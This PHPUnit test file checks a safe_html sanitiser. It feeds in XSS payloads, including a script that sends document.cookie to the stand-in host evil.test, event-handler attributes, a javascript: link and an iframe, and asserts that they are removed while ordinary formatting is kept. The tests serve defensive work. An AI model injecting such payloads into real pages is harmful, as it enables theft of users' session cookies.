<?php

namespace Tests\Unit;

use PHPUnit\Framework\TestCase;

class SafeHtmlTest extends TestCase
{
    public function test_scripts_and_event_handlers_are_removed(): void
    {
        $dirty = '<p onclick="steal()">Sea view<script>fetch("//evil.test?c="+document.cookie)</script></p>'
            . '<img src="x" onerror="alert(1)"><a href="javascript:alert(1)">x</a><iframe src="//evil.test"></iframe>';

        $clean = safe_html($dirty);

        $this->assertStringContainsString('Sea view', $clean);
        foreach (['<script', 'onclick', 'onerror', 'javascript:', '<iframe', 'document.cookie'] as $bad) {
            $this->assertStringNotContainsStringIgnoringCase($bad, $clean);
        }
    }

    public function test_formatting_is_kept(): void
    {
        $clean = safe_html('<p><strong>Pool</strong> and <em>spa</em></p><ul><li>Wi-Fi</li></ul><a href="https://example.com">site</a>');

        $this->assertStringContainsString('<strong>Pool</strong>', $clean);
        $this->assertStringContainsString('<li>Wi-Fi</li>', $clean);
        $this->assertStringContainsString('href="https://example.com"', $clean);
        $this->assertStringContainsString('rel="noopener noreferrer nofollow"', $clean);
    }

    public function test_empty_input_gives_empty_string(): void
    {
        $this->assertSame('', safe_html(null));
        $this->assertSame('', safe_html('   '));
    }
}
